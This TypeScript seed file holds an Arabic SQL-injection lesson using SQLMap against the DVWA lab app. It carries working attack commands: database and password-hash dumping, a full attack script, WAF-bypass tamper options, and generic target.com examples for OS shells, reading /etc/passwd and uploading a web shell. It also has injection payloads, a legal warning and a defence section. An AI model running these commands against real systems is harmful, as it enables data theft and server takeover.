export interface LessonContentSeed {
  type: 'heading' | 'text' | 'code' | 'image' | 'link' | 'quote' | 'info' | 'table' | 'deepdive'
  heading?: 'H2' | 'H3'
  content?: string
  code?: string
  language?: string
  imageUrl?: string
  linkUrl?: string
  linkText?: string
  order: number
}

export const SQLI_LESSON_MARKER = 'SQL Injection مع SQLMap على DVWA'

function makeTable(title: string | undefined, headers: string[], rows: string[][]): Omit<LessonContentSeed, 'order'> {
  return {
    type: 'table',
    content: JSON.stringify({ title, headers, rows }),
  }
}

const unionDeepDive = {
  badge: 'شرح تفاعلي مفصل',
  buttonLabel: 'ما هو UNION-Based SQL Injection؟',
  buttonHint: "اضغط لتفكيك `' UNION SELECT 1,2-- -` خطوة بخطوة + أمثلة بصرية + اختبار سريع",
  title: 'فهم UNION-Based SQL Injection خطوة بخطوة',
  expression: "' UNION SELECT 1,2-- -",
  intro:
    'هذا التعبير هو مثال على `UNION-Based SQL Injection`، وهي تقنية تستغل إمكانية دمج نتائج استعلامين باستخدام `UNION`. خلينا نفككه خطوة بخطوة.',
  sections: [
    {
      title: '1. شرح أجزاء التعبير',
      items: [
        {
          kind: 'table',
          headers: ['الجزء', 'وظيفته'],
          rows: [
            ["`'`", 'محاولة إغلاق النص الحالي في `SQL`'],
            ['`UNION`', 'دمج نتائج استعلامين'],
            ['`SELECT`', 'استخراج قيم أو بيانات'],
            ['`1,2`', 'إرجاع عمودين تجريبيين'],
            ['`--`', 'بدء تعليق `SQL` في بعض قواعد البيانات'],
            ['`-`', 'مسافة أو محرف إضافي للتعامل مع صيغة التعليق'],
          ],
        },
      ],
    },
    {
      title: '2. كيف يعمل UNION؟',
      items: [
        { kind: 'text', text: 'لنفترض أن الموقع ينفّذ الاستعلام التالي:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الاستعلام الأصلي',
          code: `SELECT id, username
FROM users
WHERE username = '$username';`,
        },
        { kind: 'text', text: 'عندما تكون المدخلات غير محمية، قد يحاول شخص إدخال:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الإدخال (Payload)',
          code: `' UNION SELECT 1,2-- -`,
        },
        { kind: 'text', text: 'فتصبح الفكرة المنطقية للاستعلام:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الاستعلام بعد الحقن',
          code: `SELECT id, username
FROM users
WHERE username = ''

UNION

SELECT 1,2;`,
        },
        {
          kind: 'list',
          items: [
            'الاستعلام الأول يرجع عمودين.',
            'الاستعلام الثاني يرجع عمودين.',
            'كلمة `UNION` تدمج النتائج معاً.',
          ],
        },
        {
          kind: 'merge_tables',
          tables: [
            {
              title: 'الاستعلام الأول',
              headers: ['id', 'username'],
              rows: [
                ['1', 'ahmed'],
                ['2', 'ali'],
              ],
            },
            {
              title: 'الاستعلام الثاني',
              headers: ['1', '2'],
              rows: [['1', '2']],
            },
            {
              title: 'دمج النتائج بـ `UNION`',
              headers: ['id', 'username'],
              rows: [
                ['1', 'ahmed'],
                ['2', 'ali'],
                ['1', '2'],
              ],
              highlightLastRow: true,
            },
          ],
        },
      ],
    },
    {
      title: '3. لماذا نستخدم `SELECT 1,2`؟',
      items: [
        {
          kind: 'text',
          text: 'لأننا نحتاج إلى معرفة عدد الأعمدة التي يعيدها الاستعلام الأصلي.',
        },
        {
          kind: 'code',
          language: 'sql',
          label: 'أمثلة عدد الأعمدة',
          code: `SELECT 1;       -- returns 1 column
SELECT 1,2;     -- returns 2 columns
SELECT 1,2,3;   -- returns 3 columns`,
        },
        {
          kind: 'callout',
          tone: 'warning',
          title: 'قاعدة مهمة',
          text: 'يجب أن يتساوى عدد الأعمدة في الاستعلامين عند استخدام `UNION`، ويجب أن تكون أنواع البيانات في الأعمدة المتقابلة متوافقة.',
        },
      ],
    },
    {
      title: '4. ماذا يحدث لو اختلف عدد الأعمدة؟',
      items: [
        {
          kind: 'code',
          language: 'sql',
          label: 'مثال خاطئ',
          code: `SELECT id, username
FROM users

UNION

SELECT 1,2,3;`,
        },
        {
          kind: 'callout',
          tone: 'danger',
          title: 'SQL Error',
          text: 'لأن الاستعلام الأول يرجع عمودين (`id`, `username`)، بينما الثاني يرجع ثلاثة أعمدة (`1, 2, 3`).',
        },
      ],
    },
  ],
  quiz: {
    title: '5. اختبار فهمك',
    question: 'إذا كان الاستعلام الأصلي التالي، فكم عدد القيم المطلوبة في استعلام `UNION` حتى يتوافق معه؟',
    code: `SELECT id, username, email
FROM users;`,
    language: 'sql',
    options: ['قيمة واحدة', 'قيمتان', 'ثلاث قيم', 'أربع قيم'],
    correctIndex: 2,
    explanation:
      'الاستعلام الأصلي يُرجع 3 أعمدة (`id`, `username`, `email`)، لذلك يجب أن يُرجع استعلام `UNION` أيضاً 3 قيم مثل `UNION SELECT 1,2,3-- -` حتى لا يحدث `SQL Error`.',
  },
}

const blocks: Omit<LessonContentSeed, 'order'>[] = [
  // Intro & Legal Warning
  { type: 'heading', heading: 'H2', content: SQLI_LESSON_MARKER },
  {
    type: 'info',
    content:
      'تنبيه قانوني مهم: هذا الدرس للأغراض التعليمية فقط على بيئات مختبرية قانونية مثل `DVWA`. الاختراق بدون إذن مسبق جريمة يعاقب عليها القانون.',
  },

  // Part 1: Fundamentals
  { type: 'heading', heading: 'H2', content: 'الجزء الأول: المفاهيم الأساسية' },
  { type: 'heading', heading: 'H3', content: 'ما هو `SQL Injection`؟' },
  {
    type: 'text',
    content:
      'ثغرة `SQL Injection` (حقن `SQL`) تحدث عندما تُمرَّر مدخلات المستخدم مباشرة إلى استعلام قاعدة البيانات دون تصفية أو استخدام `Prepared Statements`، مما يسمح للمهاجم بتعديل منطق الاستعلام.',
  },
  {
    type: 'code',
    language: 'sql',
    code: `-- Normal query
SELECT * FROM users WHERE id = '1';

-- Injected query
SELECT * FROM users WHERE id = '1' OR '1'='1';`,
  },
  { type: 'heading', heading: 'H3', content: 'أنواع `SQL Injection`' },
  makeTable('تصنيف أنواع حقن SQL', ['النوع', 'النوع الفرعي', 'طريقة العمل'], [
    ['`In-Band SQLi`', '`Error-based`', 'النتائج تظهر مباشرة عبر رسائل خطأ قاعدة البيانات'],
    ['`In-Band SQLi`', '`Union-based`', 'دمج استعلامات إضافية باستخدام `UNION` لإظهار النتائج'],
    ['`Blind SQLi`', '`Boolean-based`', 'لا تظهر نتائج مباشرة؛ يُستدل بالفرق بين `True` و `False`'],
    ['`Blind SQLi`', '`Time-based`', 'لا تظهر نتائج مباشرة؛ يُستدل عبر تأخير وقت الاستجابة'],
    ['`Out-of-Band SQLi`', '—', 'استخراج البيانات عبر قنوات خارجية مثل `DNS` أو `HTTP`'],
  ]),

  // Part 2: SQLMap
  { type: 'heading', heading: 'H2', content: 'الجزء الثاني: أداة `SQLMap`' },
  {
    type: 'text',
    content:
      '• أداة مفتوحة المصدر لاختبار واستغلال `SQL Injection` تلقائياً.\n• مكتوبة بلغة `Python` وتدعم جميع قواعد البيانات الشائعة.\n• تدعم جميع تقنيات الحقن واستخراج البيانات والوصول إلى نظام الملفات.',
  },
  { type: 'heading', heading: 'H3', content: 'تثبيت وتحديث `SQLMap`' },
  {
    type: 'code',
    language: 'bash',
    code: `# On Kali Linux (pre-installed)
sqlmap --version

# Manual installation
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python3 sqlmap.py --version

# On Debian / Ubuntu
sudo apt install sqlmap

# Update
sqlmap --update`,
  },
  { type: 'heading', heading: 'H3', content: 'البنية الأساسية للأمر' },
  {
    type: 'code',
    language: 'bash',
    code: `# General syntax
sqlmap -u "URL" [options]

# Example: list databases
sqlmap -u "http://target.com/page.php?id=1" --dbs`,
  },

  // Part 3: DVWA Setup
  { type: 'heading', heading: 'H2', content: 'الجزء الثالث: إعداد بيئة `DVWA`' },
  { type: 'heading', heading: 'H3', content: 'الخطوة 1: تشغيل `DVWA`' },
  {
    type: 'code',
    language: 'bash',
    code: `# Using Docker (easiest)
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa

# Or using XAMPP:
# Copy DVWA folder into htdocs then open http://localhost/dvwa`,
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 2: إعداد قاعدة البيانات' },
  {
    type: 'text',
    content:
      '1. افتح المتصفح على الرابط: `http://localhost/dvwa`\n2. سجّل الدخول بالبيانات الافتراضية: `admin` / `password`\n3. اذهب إلى `DVWA Security` واختر المستوى المطلوب (`Low` / `Medium` / `High`)\n4. اذهب إلى `Setup / Reset DB`\n5. اضغط زر `Create / Reset Database`',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 3: الحصول على `Cookie`' },
  {
    type: 'text',
    content:
      '• الطريقة الأولى (من أدوات المطور `F12`): افتح `Application` ثم `Cookies` وانسخ قيمتي `PHPSESSID` و `security`.\n• الطريقة الثانية (باستخدام `Burp Suite`): اضبط الـ `Proxy` والتقط أي طلب ثم انسخ سطر `Cookie` من الـ `Headers`.',
  },

  // Part 4: Low Level
  { type: 'heading', heading: 'H2', content: 'الجزء الرابع: المستوى المنخفض `Low`' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// Vulnerable code - Low level
if( isset( $_REQUEST[ 'id' ] ) ) {
    $id = $_REQUEST[ 'id' ];

    // No sanitization or protection!
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  { type: 'heading', heading: 'H3', content: 'نقاط الضعف في الكود' },
  {
    type: 'text',
    content:
      '• لا يوجد `Input Validation` للتحقق من نوع المدخلات.\n• لا يوجد `Prepared Statements` لفصل الكود عن البيانات.\n• لا يوجد `Escaping` للمدخلات.\n• الاستعلام يُبنى مباشرة من مدخلات المستخدم.',
  },
  { type: 'heading', heading: 'H3', content: 'الاختبار اليدوي أولاً' },
  makeTable('نتائج الاختبارات اليدوية على المستوى Low', ['#', 'نوع الاختبار', 'القيمة المُدخلة', 'النتيجة'], [
    ['1', 'اختبار أساسي', '`1`', 'تظهر بيانات المستخدم رقم `1`'],
    ['2', 'اختبار الاقتباس', "`1'`", 'يظهر خطأ `SQL` (دليل على وجود الثغرة)'],
    ['3', 'اختبار `Boolean`', "`1' OR '1'='1`", 'تظهر جميع المستخدمين في الجدول'],
    ['4', 'اختبار `UNION`', "`1' UNION SELECT 1,2-- -`", 'تظهر القيمتان `1` و `2` في الصفحة'],
  ]),
  {
    type: 'deepdive',
    content: JSON.stringify(unionDeepDive),
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 1: اكتشاف الثغرة باستخدام `SQLMap`' },
  {
    type: 'code',
    language: 'bash',
    code: `sqlmap -u "http://192.168.1.5/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=12a55a6f93f2d1ba0a2ee1f0d8b32c43;security=low" \\
       --batch`,
  },
  makeTable('شرح الخيارات الأساسية', ['الخيار', 'الوظيفة'], [
    ['`-u`', 'الرابط المستهدف مع البارامتر'],
    ['`--cookie`', 'ملفات الكوكيز للجلسة (ضروري للصفحات المحمية بتسجيل دخول)'],
    ['`--batch`', 'الإجابة التلقائية على جميع الأسئلة'],
    ['`--flush-session`', 'تجاهل نتائج الجلسة المخزنة سابقاً'],
  ]),
  {
    type: 'image',
    imageUrl: '/images/sqli/low-detect.png',
    content: 'نتيجة اكتشاف الثغرة باستخدام `SQLMap` على المستوى `Low`.',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 2: استخراج قواعد البيانات' },
  {
    type: 'code',
    language: 'bash',
    code: `# List all databases
sqlmap -u "http://192.168.1.5/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=12a55a6f93f2d1ba0a2ee1f0d8b32c43;security=low" \\
       --dbs

# With session flush
sqlmap -u "http://192.168.220.128/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       --flush-session --dbs`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-dbs.png',
    content: 'قواعد البيانات المستخرجة باستخدام خيار `--dbs`.',
  },
  {
    type: 'info',
    content:
      'تسلسل تصعيد الهجوم بعد الحصول على اسم قاعدة البيانات:\n1. عرض الجداول: `--tables -D dvwa`\n2. عرض الأعمدة: `--columns -D dvwa -T users`\n3. سحب البيانات: `--dump -D dvwa -T users`',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 3: استخراج الجداول' },
  {
    type: 'code',
    language: 'bash',
    code: `# List tables inside dvwa database
sqlmap -u "http://192.168.220.131/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=2171d30dbc8af69a49ce76159dcae15b;security=low" \\
       --flush-session --tables -D dvwa --batch`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-tables.png',
    content: 'الجداول الموجودة داخل قاعدة بيانات `dvwa`.',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 4: استخراج الأعمدة' },
  {
    type: 'code',
    language: 'bash',
    code: `# List columns inside users table
sqlmap -u "http://192.168.220.128/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       -D dvwa -T users --columns`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-columns.png',
    content: 'الأعمدة الموجودة داخل جدول `users`.',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 5: استخراج البيانات وكسر الهاش' },
  {
    type: 'code',
    language: 'bash',
    code: `# Dump usernames and password hashes
sqlmap -u "http://192.168.220.168/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       -D dvwa -T users -C user,password --dump`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-dump.png',
    content: 'استخراج أسماء المستخدمين وتجزئات كلمات المرور (`Hashes`).',
  },
  {
    type: 'text',
    content:
      'لفك الهاش وتحويله إلى كلمات مرور نصية، اسمح لأداة `SQLMap` باستخدام القاموس الافتراضي بالضغط على `Enter` عند ظهور الرسالة التالية:',
  },
  {
    type: 'code',
    language: 'text',
    code: `default dictionary file '/usr/share/sqlmap/data/txt/wordlist.txt' (press Enter)`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-cracked.png',
    content: 'كشف كلمات المرور بعد فك الهاش باستخدام قاموس `SQLMap`.',
  },
  { type: 'heading', heading: 'H3', content: 'أمر شامل للمستوى `Low` وكسر هاش فردي' },
  {
    type: 'code',
    language: 'bash',
    code: `# One-line dump for users table
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=abc123; security=low" \\
       -D dvwa -T users --dump --batch --threads=5`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-hash-crack.png',
    content: 'مثال لكسر هاش كلمة مرور بشكل فردي.',
  },

  // Part 5: Medium Level
  { type: 'heading', heading: 'H2', content: 'الجزء الخامس: المستوى المتوسط `Medium`' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// Medium level code
if( isset( $_POST[ 'id' ] ) ) {
    $id = $_POST[ 'id' ];

    // Attempted protection with mysqli_real_escape_string
    $id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);

    $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  makeTable('الفروقات عن المستوى Low', ['التغيير', 'التفصيل'], [
    ['طريقة الطلب', 'استخدام `POST` بدلاً من `GET`'],
    ['محاولة التصفية', 'استخدام دالة `mysqli_real_escape_string`'],
    ['بناء الاستعلام', 'عدم وجود علامات اقتباس حول `$id` لأنه رقم'],
    ['واجهة الإدخال', 'استخدام قائمة منسدلة `Dropdown`'],
  ]),
  {
    type: 'text',
    content:
      'رغم هذه التغييرات، لا تزال الثغرة موجودة لأن المتغير `$id` يُمرَّر كرقم بدون علامات اقتباس، وبالتالي يمكن الحقن مباشرة دون الحاجة لإغلاق اقتباس.',
  },
  {
    type: 'code',
    language: 'sql',
    code: `-- Original query
SELECT first_name, last_name FROM users WHERE user_id = $id;

-- Input: 1 OR 1=1
-- Becomes:
SELECT first_name, last_name FROM users WHERE user_id = 1 OR 1=1;`,
  },
  { type: 'heading', heading: 'H3', content: 'هجوم `SQLMap` على `Medium`' },
  {
    type: 'code',
    language: 'bash',
    code: `# Step 1: List databases using --data for POST
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       --dbs --batch

# Step 2: List tables
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       -D dvwa --tables --batch

# Step 3: Dump users table
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       -D dvwa -T users --dump --batch`,
  },
  {
    type: 'code',
    language: 'http',
    code: `# Method 2: save request from Burp Suite as request.txt
POST /dvwa/vulnerabilities/sqli/ HTTP/1.1
Host: localhost
Cookie: PHPSESSID=abc123; security=medium
Content-Type: application/x-www-form-urlencoded
Content-Length: 18

id=1&Submit=Submit`,
  },
  {
    type: 'code',
    language: 'bash',
    code: `sqlmap -r request.txt --dbs --batch`,
  },
  {
    type: 'info',
    content:
      'القوائم المنسدلة (`Dropdowns`) ليست حماية حقيقية! يمكن تجاوزها بتعديل الطلب عبر `Burp Suite` أو `curl` أو مباشرة باستخدام `SQLMap`.\nخيارات مفيدة: `--data` لبيانات `POST`، و `-p` لتحديد البارامتر المستهدف، و `--method` لتحديد نوع الطلب.',
  },

  // Part 6: High Level
  { type: 'heading', heading: 'H2', content: 'الجزء السادس: المستوى العالي `High`' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري وآلية العمل' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// High level code
if( isset( $_SESSION[ 'id' ] ) ) {
    $id = $_SESSION[ 'id' ];

    // Uses LIMIT 1 to restrict returned rows
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  {
    type: 'text',
    content:
      '• الإدخال يتم في صفحة منفصلة (`session-input.php`) والعرض في الصفحة الرئيسية.\n• البيانات تُخزَّن داخل `Session` وتُقرأ لاحقاً.\n• يستخدم الكود `LIMIT 1` لتقليل عدد الصفوف المُرجَعة.\n• الحل في `SQLMap` هو استخدام الخيار `--second-url` لفحص النتيجة في صفحة العرض.',
  },
  { type: 'heading', heading: 'H3', content: 'الهجوم باستخدام `--second-url`' },
  {
    type: 'code',
    language: 'bash',
    code: `# Input page:   http://localhost/dvwa/vulnerabilities/sqli/session-input.php
# Display page: http://localhost/dvwa/vulnerabilities/sqli/

# 1. Detect vulnerability
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --batch

# 2. List databases
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --dbs --batch

# 3. Dump users table
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       -D dvwa -T users --dump --batch`,
  },
  {
    type: 'info',
    content:
      'يتجاوز `SQLMap` شرط `LIMIT 1` تلقائياً باستخدام تعليقات `SQL` مثل `1\' OR 1=1 -- -` أو `1\' UNION SELECT user,password FROM users-- -` لإلغاء ما بعد التعليق.',
  },

  // Part 7: Advanced SQLMap options
  { type: 'heading', heading: 'H2', content: 'الجزء السابع: خيارات `SQLMap` المتقدمة' },
  makeTable('جدول الخيارات الشامل', ['الفئة', 'الخيارات', 'الاستخدام'], [
    ['الهدف', '`-u` / `-r` / `-g`', 'تحديد رابط، أو ملف طلب `HTTP`، أو بحث `Google`'],
    ['الطلب', '`--cookie` / `--data` / `--headers` / `--user-agent`', 'إرسال الكوكيز، بيانات `POST`، الرؤوس، وتغيير `User-Agent`'],
    ['الحقن', '`-p` / `--dbms` / `--technique` / `--prefix` / `--suffix`', 'تحديد البارامتر، نوع قاعدة البيانات، التقنية، البادئة واللاحقة'],
    ['الفحص', '`--level` / `--risk` / `--string` / `--not-string`', 'مستوى الفحص (`1-5`)، المخاطرة (`1-3`)، ونص التحقق من `True` / `False`'],
    ['الاستخراج', '`--dbs` / `--tables` / `--columns` / `--dump` / `--dump-all`', 'سحب قواعد البيانات، الجداول، الأعمدة، أو كامل البيانات'],
    ['النظام', '`--os-shell` / `--os-cmd` / `--file-read` / `--file-write`', 'محاولة الحصول على `Shell` أو تنفيذ أمر أو قراءة وكتابة ملفات'],
    ['الأداء', '`--threads` / `--batch` / `--flush-session` / `-v`', 'الخيوط المتوازية، التنفيذ التلقائي، مسح الجلسة، ومستوى التفاصيل (`0-6`)'],
  ]),
  makeTable('رموز تقنيات الحقن (--technique)', ['الرمز', 'التقنية'], [
    ['`B`', '`Boolean-based blind`'],
    ['`E`', '`Error-based`'],
    ['`U`', '`Union query-based`'],
    ['`S`', '`Stacked queries`'],
    ['`T`', '`Time-based blind`'],
    ['`Q`', '`Inline queries`'],
  ]),
  {
    type: 'text',
    content: 'مثال: استخدام `--technique=BEU` يشغّل تقنيات `Boolean` و `Error` و `Union` فقط.',
  },
  { type: 'heading', heading: 'H3', content: 'أمثلة متقدمة' },
  {
    type: 'code',
    language: 'bash',
    code: `# 1. Full scan with high level and risk
sqlmap -u "http://target.com/page.php?id=1" --level=5 --risk=3 --batch

# 2. Bypass WAF using tamper scripts
sqlmap -u "http://target.com/page.php?id=1" \\
       --tamper=space2comment,between,randomcase --random-agent --batch

# 3. Route traffic through Burp Suite proxy
sqlmap -u "http://target.com/page.php?id=1" --proxy="http://127.0.0.1:8080" --batch

# 4. OS shell / command execution
sqlmap -u "http://target.com/page.php?id=1" --os-shell --batch
sqlmap -u "http://target.com/page.php?id=1" --os-cmd="whoami" --batch

# 5. Read server file
sqlmap -u "http://target.com/page.php?id=1" --file-read="/etc/passwd" --batch

# 6. Upload file to server
sqlmap -u "http://target.com/page.php?id=1" \\
       --file-write="shell.php" --file-dest="/var/www/html/shell.php" --batch`,
  },

  // Part 8: Tamper Scripts
  { type: 'heading', heading: 'H2', content: 'الجزء الثامن: سكربتات `Tamper`' },
  {
    type: 'text',
    content:
      'سكربتات `Tamper` هي سكربتات `Python` تُعدّل الـ `Payload` قبل إرساله لتجاوز جدران الحماية (`WAF`) وأنظمة `IDS/IPS` وفلاتر المدخلات.',
  },
  makeTable('أهم سكربتات Tamper', ['السكربت', 'الوظيفة'], [
    ['`space2comment`', 'استبدال المسافات بتعليق `/**/`'],
    ['`space2plus`', 'استبدال المسافات بعلامة `+`'],
    ['`space2randomblank`', 'استبدال المسافات بأحرف بيضاء عشوائية'],
    ['`between`', 'استبدال `>` بـ `NOT BETWEEN 0 AND`'],
    ['`randomcase`', 'تغيير عشوائي لحالة الأحرف'],
    ['`charencode`', 'ترميز `URL`'],
    ['`base64encode`', 'ترميز `Base64`'],
    ['`apostrophemask`', "استبدال `'` بترميز `UTF-8`"],
    ['`equaltolike`', 'استبدال `=` بـ `LIKE`'],
    ['`greatest`', 'استبدال `>` بـ `GREATEST`'],
  ]),
  {
    type: 'code',
    language: 'bash',
    code: `# Single tamper script
sqlmap -u "http://target.com/page.php?id=1" --tamper=space2comment --batch

# Multiple tamper scripts
sqlmap -u "http://target.com/page.php?id=1" \\
       --tamper=space2comment,between,randomcase --batch

# List available tamper scripts
ls /usr/share/sqlmap/tamper/`,
  },

  // Part 9: Full Scenarios
  { type: 'heading', heading: 'H2', content: 'الجزء التاسع: سيناريوهات عملية كاملة' },
  { type: 'heading', heading: 'H3', content: 'السيناريو 1: سكربت هجوم كامل على `DVWA Low`' },
  {
    type: 'code',
    language: 'bash',
    code: `#!/bin/bash
TARGET="http://localhost/dvwa/vulnerabilities/sqli/"
COOKIE="PHPSESSID=your_session_id; security=low"

echo "[*] Step 1: Detect SQLi..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" --batch --output-dir="./output"

echo "[*] Step 2: List databases..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" --dbs --batch --output-dir="./output"

echo "[*] Step 3: List dvwa tables..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" -D dvwa --tables --batch --output-dir="./output"

echo "[*] Step 4: Dump users table..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" -D dvwa -T users --dump --batch --output-dir="./output"

echo "[*] Done! Check ./output folder"`,
  },
  { type: 'heading', heading: 'H3', content: 'السيناريو 2: تجاوز الحماية وكسر الهاش' },
  {
    type: 'code',
    language: 'bash',
    code: `# Stealthy scan with WAF bypass options
sqlmap -u "http://target.com/vulnerable.php?id=1" \\
       --level=5 --risk=3 \\
       --tamper=space2comment,between,randomcase \\
       --random-agent --delay=1 --timeout=30 --retries=3 \\
       --threads=1 --technique=BEUST --batch --output-dir="./output"

# Dump password hashes and attempt automatic cracking
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=abc123; security=low" \\
       -D dvwa -T users -C user,password --dump --batch --passwords`,
  },

  // Part 10: Troubleshooting
  { type: 'heading', heading: 'H2', content: 'الجزء العاشر: استكشاف الأخطاء' },
  makeTable('المشاكل الشائعة وحلولها', ['المشكلة', 'الحل المقترح'], [
    ['`connection timed out`', 'تأكد من صحة الرابط واستخدم `--timeout=60`'],
    ['`parameter does not appear to be injectable`', 'جرّب رفع الفحص بـ `--level=5 --risk=3`'],
    ['`target URL is not stable`', 'استخدم `--string` أو `--not-string` لتحديد الفرق بين الاستجابات'],
    ['`blocked by WAF`', 'استخدم `--tamper` وقلّل قيمة `--threads`'],
    ['`CSRF token detected`', 'استخدم `--csrf-token` أو `--eval`'],
  ]),
  {
    type: 'code',
    language: 'bash',
    code: `# Very verbose output
sqlmap -u "URL" -v 6 --batch

# Ignore cached session
sqlmap -u "URL" --flush-session --batch

# Test connectivity only
sqlmap -u "URL" --test-connection --batch

# Show payloads being used
sqlmap -u "URL" -v 3 --batch`,
  },

  // Part 11: Defense
  { type: 'heading', heading: 'H2', content: 'الجزء الحادي عشر: الحماية من `SQL Injection`' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// Correct approach: Prepared Statements

// Using PDO
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);

// Using MySQLi
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id = ?");
$stmt->bind_param("i", $id);
$stmt->execute();
?>`,
  },
  {
    type: 'text',
    content:
      '• استخدم `Prepared Statements` دائماً.\n• استخدم `ORM` مثل `Laravel Eloquent` أو `Django ORM`.\n• تحقق من نوع المدخلات (`Input Validation`) وطبّق `Whitelist`.\n• قلّل صلاحيات حساب قاعدة البيانات (`Least Privilege`).\n• أخفِ رسائل الخطأ التفصيلية عن المستخدمين.\n• استخدم `WAF` وحدّث البرمجيات باستمرار وافحص الكود بأدوات `SAST`.',
  },

  // Quick Summary
  { type: 'heading', heading: 'H2', content: 'ملخص الأوامر السريع' },
  {
    type: 'code',
    language: 'bash',
    code: `# --- LOW LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="security=low; PHPSESSID=xxx" --dbs --batch

# --- MEDIUM LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="security=medium; PHPSESSID=xxx" \\
       --data="id=1&Submit=Submit" --dbs --batch

# --- HIGH LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="security=high; PHPSESSID=xxx" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --dbs --batch

# --- Full Dump ---
sqlmap -u "URL" --cookie="xxx" -D dvwa -T users --dump --batch`,
  },
  {
    type: 'link',
    linkUrl: 'https://portswigger.net/web-security/sql-injection',
    linkText: 'PortSwigger SQL Injection Guide',
  },
]

export const sqliLessonContent: LessonContentSeed[] = blocks.map((block, index) => ({
  ...block,
  order: index,
}))
